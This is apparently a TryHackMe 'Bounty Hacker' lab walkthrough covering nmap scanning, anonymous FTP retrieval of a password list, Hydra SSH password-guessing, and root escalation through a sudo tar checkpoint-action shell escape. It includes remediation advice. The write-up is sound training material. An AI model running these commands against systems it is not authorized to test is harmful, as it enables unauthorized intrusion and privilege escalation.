# Bounty Hacker — TryHackMe Walkthrough

A walkthrough of the **Bounty Hacker** room on TryHackMe, covering network reconnaissance, anonymous FTP access, credential discovery, SSH password-guessing using the recovered password list, and Linux privilege escalation through an unsafe `sudo` configuration for `tar`.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, and passwords are lab-specific and should not be reused elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Bounty Hacker |
| Difficulty | Easy |
| Operating System | Ubuntu Linux (the report's SSH banner identifies Ubuntu 16.04.6 LTS) |
| Machine Type | Boot2Root |
| Primary Services | FTP (21), SSH (22), HTTP (80) |
| Main Vulnerabilities | Anonymous FTP access, exposed password list, weak SSH credentials, unsafe sudo permission for `tar` |
| Initial Access | SSH using credentials recovered from FTP files |
| Privilege Escalation | Sudo-enabled `tar` abused to spawn a privileged shell |
| Final Access | Root |

## Scope

The assessment covers the exposed FTP, SSH, and HTTP services on the TryHackMe target. The demonstrated attack path uses anonymous FTP access to retrieve files, analyzes the recovered content to identify a password list and a username, tests the resulting credentials against SSH, and then examines local sudo permissions to identify a route to root.

## Objectives

- Perform network reconnaissance and identify exposed services.
- Test FTP for anonymous access and enumerate accessible files.
- Retrieve and inspect `locks.txt` and `task.txt`.
- Use the discovered username and password candidates to obtain SSH access.
- Retrieve the user flag.
- Enumerate sudo privileges and identify the permitted `tar` command.
- Use the documented `tar` privilege-escalation technique to obtain root access.
- Retrieve the root flag.

## Skills & Tools

`Nmap` · `FTP` · `SSH` · `Hydra` · `Linux Enumeration` · `sudo` · `GTFOBins` · `tar`

## Attack Path

```text
Network reconnaissance
        |
        v
Anonymous FTP access (port 21)
        |
        v
Download locks.txt and task.txt
        |
        v
Identify username + password candidates
        |
        v
SSH access (port 22)
        |
        v
Retrieve user flag
        |
        v
Enumerate sudo permissions
        |
        v
Abuse sudo-enabled tar via GTFOBins
        |
        v
Root shell and root flag
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection. The supplied scan identifies FTP, SSH, and HTTP as exposed services. FTP permits anonymous login, making it the first service to investigate.

```bash
nmap -p- -sC -sV -T4 <TARGET_IP>
```

![Nmap service enumeration](assets/01-nmap-enumeration.png)

### 2. Anonymous FTP Enumeration

Connect to the FTP service and try the anonymous account. The report shows that login succeeds and the directory contains two files: `locks.txt` and `task.txt`. Download both for offline inspection.

```bash
ftp <TARGET_IP>
# Username: anonymous
ls
get locks.txt
get task.txt
bye
```

![Anonymous FTP login and file listing](assets/02-anonymous-ftp-access.png)

The `locks.txt` file contains password candidates, while `task.txt` contains task notes that help identify the account name. Treat both files as sensitive information exposed through the FTP service.

![Password candidates in locks.txt](assets/03-password-list-locks-txt.png)

![Task notes in task.txt](assets/04-task-list-task-txt.png)

### 3. SSH Credential Testing

Use the username identified from the task notes together with the password candidates recovered from `locks.txt`. The original report demonstrates testing the candidate list against SSH and successfully identifying valid credentials.

For an authorized lab, Hydra can test a known username against the recovered list:

```bash
hydra -l <USERNAME> -P locks.txt ssh://<TARGET_IP>
```

Use the recovered credentials to connect:

```bash
ssh <USERNAME>@<TARGET_IP>
```

![SSH password testing](assets/05-ssh-password-enumeration.png)

### 4. User Flag

After obtaining an SSH session, enumerate the user's home directory and read the user flag.

```bash
whoami
ls -la
cat user.txt
```

![SSH session and user flag](assets/06-user-flag.png)

### 5. Privilege Escalation — Sudo `tar`

Check the commands available through sudo:

```bash
sudo -l
```

The report shows that the user is permitted to run `tar` with elevated privileges. This is unsafe because `tar` can be used to execute an action that launches a shell. GTFOBins documents this class of abuse.

The demonstrated command is:

```bash
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

![Sudo permissions showing tar](assets/07-sudo-permissions.png)

![GTFOBins tar privilege-escalation reference](assets/08-gtfobins-tar-technique.png)

Verify the resulting privilege context and retrieve the root flag:

```bash
whoami
id
cat /root/root.txt
```

![Root shell and root flag](assets/09-root-flag.png)

## Security Findings

| Finding | Impact | Severity | Evidence |
|---|---|---|---|
| Anonymous FTP access exposed files | Unauthenticated users could retrieve internal files, including a password list and task notes. | High | FTP login and file listing in the walkthrough |
| Password material stored in an accessible file | Exposed password candidates could be used in credential attacks against other services. | High | `locks.txt` retrieved from FTP |
| Weak/reused SSH credentials | A password from the recovered candidate list provided SSH access. | High | Successful SSH authentication shown in the report |
| Excessive sudo permission for `tar` | The permitted binary could be abused to execute a privileged shell and compromise the host. | Critical | `sudo -l` output and GTFOBins technique |

*Severity ratings are qualitative assessments for this lab scenario, not results from a formal CVSS calculation.*

## Remediation

- Disable anonymous FTP access unless there is a documented business requirement.
- Remove sensitive files and password lists from public or anonymously accessible directories.
- Do not store plaintext or reusable password material on services accessible to unauthenticated users.
- Enforce unique, strong passwords and use SSH key-based authentication where appropriate.
- Restrict SSH access, apply rate limiting, and monitor repeated authentication failures.
- Remove unnecessary sudo permissions, especially permissions for binaries capable of spawning commands or shells.
- Apply least privilege and regularly review `/etc/sudoers` and included sudoers files.
- Monitor FTP and SSH logs for unusual access and credential-guessing activity.

## References

- [TryHackMe — Bounty Hacker](https://tryhackme.com/room/cowboyhacker)
- [GTFOBins — tar](https://gtfobins.github.io/gtfobins/tar/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Hydra — THC documentation](https://github.com/vanhauser-thc/thc-hydra)

---

**Note:** Replace `<TARGET_IP>` and `<USERNAME>` with values from your own active TryHackMe session. Screenshots are embedded directly below the relevant steps and are stored in the `assets/` directory.
